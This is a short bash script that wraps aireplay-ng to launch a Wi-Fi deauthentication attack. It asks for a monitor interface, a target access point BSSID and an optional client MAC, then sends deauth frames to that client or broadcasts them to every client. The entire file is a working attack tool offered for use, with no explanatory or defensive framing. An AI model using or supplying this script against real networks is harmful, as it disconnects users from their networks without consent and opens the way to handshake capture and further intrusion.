#!/bin/bash

read -p "Monitor interface: " iface
read -p "AP BSSID: " bssid
read -p "Client MAC (leave blank for broadcast): " client

if [ -z "$client" ]; then
  aireplay-ng --deauth 20 -a $bssid $iface
else
  aireplay-ng --deauth 20 -a $bssid -c $client $iface
fi
